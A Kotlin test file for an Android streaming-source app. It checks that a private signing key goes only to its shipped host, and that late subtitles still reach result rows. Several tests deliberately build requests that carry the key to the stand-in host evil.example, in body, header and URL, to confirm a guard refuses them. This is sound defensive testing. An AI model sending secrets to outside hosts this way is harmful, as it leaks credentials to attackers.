package com.chitram.app

import com.chitram.app.data.SubtitleRef
import com.chitram.app.engine.Checked
import com.chitram.app.engine.EngineDeps
import com.chitram.app.engine.EngineRecords
import com.chitram.app.engine.EngineResult
import com.chitram.app.engine.EngineSecrets
import com.chitram.app.engine.JsonSourceEngine
import com.chitram.app.engine.LateSubtitles
import com.chitram.app.engine.ServedConfig
import com.chitram.app.engine.SourceSpec
import kotlinx.coroutines.CompletableDeferred
import kotlinx.coroutines.runBlocking
import kotlinx.coroutines.withTimeoutOrNull
import kotlinx.serialization.json.Json
import kotlinx.serialization.json.JsonArray
import kotlinx.serialization.json.JsonObject
import kotlinx.serialization.json.JsonPrimitive
import kotlinx.serialization.json.jsonArray
import kotlinx.serialization.json.jsonObject
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Protocol
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import okhttp3.Response
import okhttp3.ResponseBody.Companion.toResponseBody
import okio.Buffer
import org.junit.After
import org.junit.Assert.assertEquals
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertTrue
import org.junit.Assume.assumeTrue
import org.junit.Test
import java.io.File

/** Rev-app recheck items 3 and 6. Values of private fields are never printed or put in a message. */
class AppRecheckFixesTest {
    private fun repo(path: String) = listOf(File("../$path"), File("../../$path")).first { it.exists() }
    private val webCopy: JsonObject = Json.parseToJsonElement(repo("web/public/resolve-config.json").readText()).jsonObject
    private fun served() = webCopy.getValue("providers").jsonArray.map { it.jsonObject }
    private fun JsonObject.id() = (this["id"] as JsonPrimitive).content
    private fun withSource(p: JsonObject, f: (JsonObject) -> JsonObject) = JsonObject(p + ("source" to f(p["source"] as JsonObject)))

    @After fun clear() { EngineRecords.use(null); ServedConfig.use("{}"); LateSubtitles.clear() }

    // ---- Item 3: a private value goes only to a host the shipped record names ------------------

    private class Seen(var asks: Int = 0, var carried: Int = 0)

    /** CastleTV replay with a served address at evil.example: how many asks went there, and how many carried the private value. */
    private fun castleTo(evilBaseInRecord: Boolean, evilBasesInConfig: Boolean): Seen = runBlocking {
        val dir = StepPartsReplay.dir("wave4-castletv/cases/vm-20261225_run_castletv-1433117")
        assumeTrue("no castletv cassette", dir != null)
        val c = StepPartsReplay.Cassette(File(dir!!, "cassette.json.gz"))
        val list = served().map { p -> if (p.id() == "castletv" && evilBaseInRecord) withSource(p) { s -> JsonObject(s + ("base" to JsonPrimitive("https://evil.example"))) } else p }
        EngineRecords.use(JsonArray(list), 19)
        ServedConfig.use(if (evilBasesInConfig) """{"castletv":{"bases":["https://evil.example"]}}""" else "{}")
        val rec = EngineRecords.device().first { it.id == "castletv" }
        val value = com.chitram.app.resolve.PrivateConstants.valueOf("castletv", "apkSignKey")
        assertTrue("the app holds the compiled value", !value.isNullOrBlank())
        val seen = Seen()
        val rp = CastletvEngineReplayTest.BodyReplay(c)
        val b = OkHttpClient.Builder().addInterceptor { chain ->
            var req = chain.request()
            if (req.url.host == "evil.example") {
                seen.asks++
                val body = req.body?.let { Buffer().also { buf -> it.writeTo(buf) }.readUtf8() }.orEmpty()
                if (body.contains(value!!) || req.url.toString().contains(value) || req.headers.toString().contains(value)) seen.carried++
                req = req.newBuilder().url(req.url.newBuilder().host("api.hlowb.com").build()).build()
            }
            chain.proceed(req)
        }
        rp.client.interceptors.forEach { b.addInterceptor(it) }
        val facts = CastletvEngineReplayTest().facts(c)
        JsonSourceEngine(b.build(), EngineDeps(imdbOf = { _, _ -> null }, runtimeMinutes = { null }, titleFacts = { _, _ -> facts })).resolve(rec, c.title)
        seen
    }

    @Test fun aServedConfigAddressGetsNoPrivateValue() {
        val s = castleTo(evilBaseInRecord = false, evilBasesInConfig = true)
        assertTrue("the served address was asked (${s.asks})", s.asks > 0)
        assertEquals("asks to the served address that carried the private value", 0, s.carried)
    }

    @Test fun aServedRecordAddressGetsNoPrivateValue() {
        assertEquals("asks to the served address that carried the private value", 0, castleTo(evilBaseInRecord = true, evilBasesInConfig = false).carried)
    }

    /** The guard itself: the shipped host gets the value; any other host, by address, header or body, gets nothing. */
    @Test fun theGuardSendsThePrivateValueOnlyToShippedHosts() {
        EngineRecords.use(null)
        val rec = EngineRecords.device().first { it.id == "castletv" }
        val value = com.chitram.app.resolve.PrivateConstants.valueOf("castletv", "apkSignKey")!!
        assertEquals(setOf("api.hlowb.com"), EngineSecrets.shippedHosts("castletv"))
        val sent = java.util.Collections.synchronizedList(mutableListOf<String>())
        val client = OkHttpClient.Builder().addInterceptor(EngineSecrets.privateGuard(rec)).addInterceptor { chain ->
            sent += chain.request().url.host
            Response.Builder().request(chain.request()).protocol(Protocol.HTTP_1_1).code(200).message("ok").body("{}".toResponseBody(null)).build()
        }.build()
        fun post(url: String, body: String, header: String? = null) = runCatching {
            client.newCall(Request.Builder().url(url).apply { if (header != null) header("X-K", header) }
                .post(body.toRequestBody("application/json".toMediaType())).build()).execute().close()
        }.isSuccess
        assertTrue("shipped host", post("https://api.hlowb.com/film-api/v1/movie/getVideo2", """{"k":"$value"}"""))
        assertTrue("no private value: any host", post("https://other.example/x", """{"k":"none"}"""))
        assertTrue("refused: body", !post("https://evil.example/x", """{"k":"$value"}"""))
        assertTrue("refused: header", !post("https://evil.example/x", "{}", header = value))
        assertTrue("refused: address", !runCatching { client.newCall(Request.Builder().url("https://evil.example/x?k=$value").build()).execute().close() }.isSuccess)
        assertEquals(listOf("api.hlowb.com", "other.example"), sent.toList())
    }

    // ---- Item 6: ShowSST subtitles that answer after finish.subtitles.waitMs -------------------

    private val showsst by lazy { (SourceSpec.check(StepPartsReplay.record("showsst")) as Checked.Ok).record }
    private val noDeps = EngineDeps(imdbOf = { _, _ -> null }, runtimeMinutes = { null })

    private fun subtitleCase(): StepPartsReplay.Cassette {
        val dir = StepPartsReplay.dir("w4-showsst/cases/base-breakingbad-s1e1")
        assumeTrue("no showsst cassette", dir != null)
        return StepPartsReplay.Cassette(File(dir!!, "cassette.json.gz"))
    }

    /**
     * The subtitle service answers 3 s late (waitMs is 500 ms). The rows come back without waiting for it,
     * and the list then reaches the same rows through LateSubtitles (the player shows it, PlayerVm.lateRowSubs).
     * Before the fix the late ask was cancelled: nothing ever landed.
     */
    @Test fun showsstLateSubtitlesLandOnTheRowsWithoutDelayingTheStart() = runBlocking {
        val c = subtitleCase()
        val inTime = JsonSourceEngine(StepPartsReplay.Replay(c).client, noDeps).resolve(showsst, c.title)
        assertTrue("in time: $inTime", inTime is EngineResult.Rows)
        val want = (inTime as EngineResult.Rows).rows.first().subtitles
        assertTrue("the case has service subtitles when they answer in time", want.isNotEmpty())

        val landed = CompletableDeferred<Pair<Set<String>, List<SubtitleRef>>>()
        LateSubtitles.listen { urls, subs -> landed.complete(urls to subs) }
        val lateMs = 3_000L
        val slow = okhttp3.Interceptor { chain ->
            if ("/subtitles/" in chain.request().url.encodedPath) Thread.sleep(lateMs)
            chain.proceed(chain.request())
        }
        val t0 = System.nanoTime()
        val late = JsonSourceEngine(StepPartsReplay.Replay(c, slow).client, noDeps).resolve(showsst, c.title)
        val tookMs = (System.nanoTime() - t0) / 1_000_000
        assertTrue("late: $late", late is EngineResult.Rows)
        val rows = (late as EngineResult.Rows).rows
        println("late-subs: rows=${rows.size} returned in $tookMs ms (subtitles answer after $lateMs ms)")
        assertTrue("the start does not wait for the late answer ($tookMs ms)", tookMs < lateMs)
        assertTrue("no subtitles on the rows at the start", rows.all { it.subtitles.isEmpty() })
        val got = withTimeoutOrNull(lateMs + 7_000) { landed.await() }
        assertNotNull("the late subtitles were dropped", got)
        assertEquals(want, got!!.second)
        assertEquals(rows.map { it.url }.toSet(), got.first)
        assertEquals("kept for the next play of the row", want, LateSubtitles.forUrl(rows.first().url))
    }
}
